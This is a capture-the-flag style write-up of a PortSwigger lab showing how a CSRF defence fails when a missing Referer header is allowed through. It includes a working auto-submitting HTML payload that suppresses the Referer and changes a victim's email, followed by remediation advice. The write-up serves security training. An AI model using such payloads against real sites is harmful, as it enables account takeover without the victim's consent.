# Lab: CSRF Where Referer Validation Depends on Header Being Present  

**Difficulty:** Practitioner  
**Category:** Cross-Site Request Forgery (CSRF)  
**Status:** Solved

## 1. Vulnerability Overview

This lab demonstrates a CSRF vulnerability caused by insecure fallback behavior in Referer-based validation.

The application attempts to prevent cross-origin requests by checking the `Referer` header. However, its validation logic has an insecure fallback: when the `Referer` header is missing, the application allows the request instead of rejecting it.

An attacker can exploit this behavior by hosting a malicious HTML page that suppresses the `Referer` header and automatically submits a cross-origin POST request.

The victim's authenticated browser then performs an account email change without their consent.

**Affected endpoint:**

```http
POST /my-account/change-email
```

**Affected parameter:**

```text
email
```

## 2. Initial Investigation

### Step 1: Log in and capture the request

First, log in to the application using the provided credentials:

```text
Username: wiener
Password: peter
```

Navigate to the account page and change the email address.

Capture the resulting request using Burp Suite.

Original request:

```http
POST /my-account/change-email HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Origin: https://YOUR-LAB-ID.web-security-academy.net
Referer: https://YOUR-LAB-ID.web-security-academy.net/my-account?id=wiener
Cookie: session=YOUR_SESSION_COOKIE

email=abc%40net.com
```

### Step 2: Analyze the request

Important observations:

- The endpoint uses POST to perform a state-changing action.
- The request contains an authenticated session cookie.
- No CSRF token is visible in the captured request.
- The request contains both `Origin` and `Referer` headers.

The presence of the Referer header suggests that the application might use it to validate the request's origin.

However, this needs to be tested rather than assumed.

## 3. Referer Validation Investigation

### Step 3: Test the request without the Referer header

Send the captured request to Burp Repeater.

Remove only the following header:

```http
Referer: https://YOUR-LAB-ID.web-security-academy.net/my-account?id=wiener
```

Keep the following elements unchanged:

- HTTP method and endpoint.
- Origin header.
- Session cookie.
- Request body.
- Content-Type header.

Then send the modified request.

### Observation

The server responded with:

```http
HTTP/1.1 302 Found
```

A redirect response alone does not prove that the action succeeded. Therefore, the account page was reloaded to verify the result.

The email address had successfully changed.

**Finding:** The application accepted the state-changing request even when the Referer header was completely absent.

This confirmed the insecure fallback behavior.

### Why was this important?

The application does not properly reject requests when the Referer header is missing.

Its behavior is consistent with the following vulnerable validation logic:

```text
IF Referer header exists:
    Validate whether it belongs to the trusted origin.
ELSE:
    Allow the request.
```

The problem is the final fallback.

An attacker can deliberately suppress the Referer header and bypass this validation mechanism.

## 4. Vulnerable Code Analysis

The exact server-side source code was not available. However, the observed behavior suggests a validation flaw similar to:

```javascript
if (referer) {
    if (!referer.startsWith(trustedOrigin)) {
        rejectRequest();
    }
}

// Missing Referer is not rejected.
// Request processing continues.
changeEmail();
```

This is an illustrative example of the suspected logic, not the application's actual source code.

The correct approach is to fail closed when the request cannot be verified.

## 5. Proof of Concept (PoC)

### Step 1: Open the Exploit Server

Navigate to the PortSwigger Exploit Server.

Place the following HTML code inside the Body section:

```html
<html>
<head>
    <meta name="referrer" content="no-referrer">
</head>
<body>

    <form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email"
          method="POST">

        <input type="hidden"
               name="email"
               value="csrf-test@web-security-academy.net">

    </form>

    <script>
        document.forms[0].submit();
    </script>

</body>
</html>
```

Replace `YOUR-LAB-ID` with the actual lab hostname.

### Step 2: Understand the PoC

**A. Suppress the Referer header**

```html
<meta name="referrer" content="no-referrer">
```

This sets the page's Referrer Policy to `no-referrer`.

As a result, the browser does not include the Referer header in outgoing requests from this page.

Note: This suppresses the Referer header, not necessarily the Origin header.

**B. Create the cross-origin POST request**

```html
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email"
      method="POST">
```

The form targets the vulnerable email-change endpoint.

**C. Supply the attacker's chosen email address**

```html
<input type="hidden"
       name="email"
       value="csrf-test@web-security-academy.net">
```

The hidden input supplies the email address without requiring any user interaction.

**D. Automatically submit the form**

```javascript
document.forms[0].submit();
```

This submits the form automatically when the exploit page loads.

No additional click is required.

## 6. Attack Flow

The attack works through the following sequence:

1. The attacker creates an HTML page on the Exploit Server.
2. The page sets the Referrer Policy to `no-referrer`.
3. The victim visits the attacker's page while authenticated to the vulnerable application.
4. JavaScript automatically submits a cross-origin POST request.
5. The browser suppresses the Referer header.
6. The victim's authenticated session cookie accompanies the request under the browser's applicable cookie policies.
7. The application receives the request without a Referer header.
8. Its insecure fallback allows the request.
9. The victim's email address is changed without their consent.

## 7. Exploit Verification

After saving the HTML page:

1. Click **Store** in the Exploit Server.
2. Click **View exploit** to test the page in your own authenticated browser session.
3. Reload the account page and verify whether the email address changed.
4. Once the PoC works, return to the Exploit Server.
5. Click **Deliver exploit to victim**.
6. Confirm that the lab is marked as solved.

**Result:** The lab was successfully solved using a cross-origin POST form submission with the Referer header suppressed.

## 8. Impact

An attacker could exploit this vulnerability to perform unauthorized account actions on behalf of authenticated users.

Depending on the application's functionality, potential impacts include:

- Unauthorized email address modification.
- Account recovery manipulation.
- Unauthorized profile changes.
- Other state-changing actions exposed to CSRF.

The actual impact depends on which endpoints have the same validation weakness.

## 9. Remediation

Developers should implement the following protections:

**1. Fail closed when Referer is missing**

Do not automatically trust a request just because its Referer header is absent.

**2. Validate Origin and Referer properly**

Compare the origin against a strict allowlist. Avoid insecure string matching.

**3. Implement CSRF tokens**

Use unpredictable, session-bound CSRF tokens and validate them server-side for state-changing requests.

**4. Configure SameSite cookies**

Use appropriate `SameSite` cookie attributes to reduce cross-site cookie transmission. This should be an additional defense, not the only CSRF protection.

**5. Reject unverified requests**

If neither a valid Origin nor a valid Referer is available, reject sensitive state-changing requests unless there is a properly designed alternative validation mechanism.

## 10. Key Learning Points

- Referer-based CSRF protection can fail when missing headers are handled insecurely.
- Removing a security-related header can be a useful testing technique.
- Burp Repeater helps isolate individual request components during investigation.
- A `302 Found` response is not sufficient proof of a successful state change; verify the actual account state.
- `Referrer-Policy: no-referrer` can suppress the Referer header on outgoing requests.
- The Origin header and Referer header serve different purposes.
- A CSRF defense should reject untrusted or unverifiable state-changing requests rather than silently allowing them.
- Always verify the exploit using the actual browser context because browser cookie policies affect whether authenticated cross-origin requests work.

## 11. Real-World Testing Methodology

During an authorized penetration test or bug bounty engagement, use this investigation sequence:

1. Identify sensitive state-changing endpoints such as email changes, password changes, and profile updates.
2. Capture legitimate requests and inspect authentication cookies, CSRF tokens, Origin, and Referer headers.
3. Test whether CSRF tokens are required, validated, and bound to the user's session.
4. Test Referer and Origin validation independently.
5. Remove the Referer header in a controlled request and inspect the server's behavior.
6. Verify whether the action actually succeeds, rather than relying only on HTTP status codes.
7. Build an HTML-based PoC when the application behavior indicates a bypass.
8. Verify the PoC using a separate authorized test account or the program's approved testing procedure.
9. Document the request, response, validation bypass, and demonstrated security impact.

**Final takeaway:** Never assume that checking the Referer header automatically provides reliable CSRF protection. The way an application handles a missing Referer header is just as important as how it validates a present one.
